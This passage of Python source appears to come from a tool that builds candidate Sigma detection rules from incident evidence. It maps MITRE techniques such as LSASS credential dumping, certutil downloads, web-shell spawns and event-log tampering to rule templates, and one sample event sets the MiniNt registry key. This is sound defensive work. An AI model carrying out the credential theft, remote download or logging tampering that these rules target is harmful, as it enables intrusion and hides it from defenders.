                ("Another program with the same words", "negative", {"Image": "C:\\Program Files\\Vendor\\regtool.exe", "CommandLine":
                                                                     "regtool.exe add HKLM\\SYSTEM\\CurrentControlSet\\Control\\MiniNt"})],
    }[form]
    tests = [{"name": "Observed in this case (from the record)", "kind": "positive", "from_evidence": True, "event": fields}]
    tests += [{"name": n, "kind": k, "from_evidence": False, "event": f} for n, k, f in other]
    return _built(forms[form], tests, "logging_tampering", ev, _victim(ev, fields.get("TargetObject", ""), fields.get("Details", ""))), None


_TEMPLATES = {
    "MAP-T1547.001-REGISTRY-RUN-KEY": _registry_candidate,
    "MAP-T1566.002-LINK-THEN-DNS": _domain_candidate,
    "EP-T1047-WMI-PROVIDER-SPAWN": _wmi_spawn_candidate,
    "EP-T1204.002-OFFICE-SPAWNS-INTERPRETER": _office_spawn_candidate,
    "EP-T1105-CERTUTIL-DOWNLOAD": _certutil_download_candidate,
    "MAP-T1098.003-CLOUD-ROLE-ASSIGNED": _cloud_role_candidate,
    **{rule_id: _command_line_candidate for rule_id in _CMD_SPECS},
    "EP-T1003.001-DUMP-COMMAND": _lsass_dump_candidate,
    "EP-T1105-CERTUTIL-DOWNLOAD-IN-COMMAND": _certutil_in_command_candidate,
    "EP-T1003.001-LSASS-DUMP-FILE": _lsass_dump_file_candidate,
    "EP-T1036.005-OS-PROCESS-NAME-OUTSIDE-WINDOWS": _masquerade_candidate,
    "EP-T1505.003-WEB-SERVER-SPAWNS-SHELL": _web_shell_candidate,
    **{rule_id: _security_candidate for rule_id in _SEC_SPECS},
    "EP-T1562.002-EVENTLOG-REGISTRY": _eventlog_registry_candidate,
}


def eligibility(verdict: str, reason_codes: list[str]) -> Optional[str]:
    """Owner decision 2026-12-02: insufficient or contradictory evidence gets no rule."""
    if verdict == "insufficient":
        return "INSUFFICIENT_EVIDENCE"
    if any(c.startswith("CONTRADICTORY_EVIDENCE") for c in reason_codes):
        return "CONTRADICTORY_EVIDENCE"
    return None


def _fp_assessment(rule: dict[str, Any], tests: list[dict[str, Any]], victim_values: list[str], indicator: bool) -> dict[str, Any]:
    values = [str(v).lower() for sel in rule["detection"].values() if isinstance(sel, dict)
              for vs in sel.values() for v in (vs if isinstance(vs, list) else [vs])]
    risks = list(rule["falsepositives"])
    constants = sorted({v for v in victim_values if v and v in values})  # a victim value copied as a rule value
    if constants:
        risks.append("Contains values unique to this machine or user; it may not catch the same behaviour elsewhere.")
    short = [v for v in values if len(v.strip("\\. ")) < 4]
    if short:
        risks.append("Very short match values can match far more than intended.")
    negatives = [t for t in tests if t["kind"] == "negative"]
    if indicator:
        band = "UNKNOWN"
        risks.append("Indicator rule: it matches only this value and should be reviewed and retired when stale.")
    elif constants or short:
        band = "HIGH_RISK"
    else:
        band = "LOWER_RISK_UNMEASURED"
    return {"band": band, "risks": risks, "benign_examples_tried": len(negatives),
            "benign_examples_matched": sum(1 for t in negatives if t["matched"]), "statement": NOT_EFFECTIVENESS}


def _evidence_ref(o: Any) -> dict[str, Any]:
    """Reference to the preserved record behind a canonical observation or a SIEM/Sysmon event."""
    if hasattr(o, "event_key"):
        return {"evidence_id": str(o.event_key), "evidence_type": o.evidence_type or f"{o.source_type} event {o.source_event_id}",
                "source_system": o.source_type, "raw_sha256": o.raw_sha256}
    return {"evidence_id": str(o.key), "evidence_type": o.evidence_type, "source_system": o.source_system, "raw_sha256": o.raw_sha256}


def detection_candidates(case_id: str, result: Any) -> dict[str, Any]:
    """Candidates and abstentions for every rule-matched finding of a deterministic investigation result."""
    candidates: list[dict[str, Any]] = []
    abstentions: list[dict[str, Any]] = []
    seen_rules: dict[str, dict[str, Any]] = {}
    seen_abstentions: set[tuple[str, str]] = set()
    for index, analysis in enumerate(result.incidents):
        verdict = analysis.assessment.verdict.value
        reasons = list(analysis.assessment.reason_codes)
        by_key = {o.key: o for o in analysis.observations}
        for mapping in analysis.mitre:
            finding = {"incident": index + 1, "technique_id": mapping.technique_id, "technique_name": mapping.technique_name,
                       "rule_id": mapping.rule_id, "verdict": verdict}
            code = eligibility(verdict, reasons) or _ABSTAIN_BY_RULE.get(mapping.rule_id)
            built = None
            if code is None:
                template = _TEMPLATES.get(mapping.rule_id)
                if template is None:
                    code = "NO_TEMPLATE"
                else:
                    evidence = [by_key[k] for k in mapping.evidence_keys if k in by_key]
                    built, code = template(case_id, mapping, evidence, list(analysis.observations), tuple(analysis.events))
            if built is None:
                if (mapping.rule_id, code) not in seen_abstentions:
                    seen_abstentions.add((mapping.rule_id, code))
                    abstentions.append({**finding, "reason_code": code, "explanation": ABSTAIN_TEXT[code]})
                continue
            rule = built["rule"]
            text = serialize(rule)
            if text in seen_rules:  # the same rule from another incident: keep that incident's evidence, not a second copy
                first = seen_rules[text]
                known = {e["evidence_id"] for e in first["evidence"]}
                first["evidence"] += [r for r in (_evidence_ref(o) for o in built["evidence"] if o is not None) if r["evidence_id"] not in known]
                if index + 1 not in first["also_in_incidents"] and index + 1 != first["incident"]:
                    first["also_in_incidents"].append(index + 1)
                continue
            validation = validate_rule(yaml.safe_load(text))
            tests = []
            for t in built["tests"]:
                matched = validation["passed"] and rule_matches(rule, t["event"])
                tests.append({**t, "matched": matched, "passed": matched == (t["kind"] == "positive")})
            fp = _fp_assessment(rule, tests, built["victim_values"], built["indicator"])
            ok = validation["passed"] and all(t["passed"] for t in tests)
            candidates.append({
                **finding,
                "behaviour": built["behaviour"],
                "indicator_rule": built["indicator"],
                "state": "VALIDATED" if ok else "DRAFT",
                "rule": rule,
                "sigma_yaml": text,
                "rule_sha256": hashlib.sha256(text.encode("utf-8")).hexdigest(),
                "validation": validation,
                "tests": tests,
                "false_positive_assessment": fp,
                "evidence": [_evidence_ref(o) for o in built["evidence"] if o is not None],
                "limitation": mapping.limitation,
                "also_in_incidents": [],
            })
            seen_rules[text] = candidates[-1]
    return {"schema": "detection-candidates-v1", "generator": GENERATOR_VERSION, "candidates": candidates,
            "abstentions": abstentions, "statement": NOT_EFFECTIVENESS}
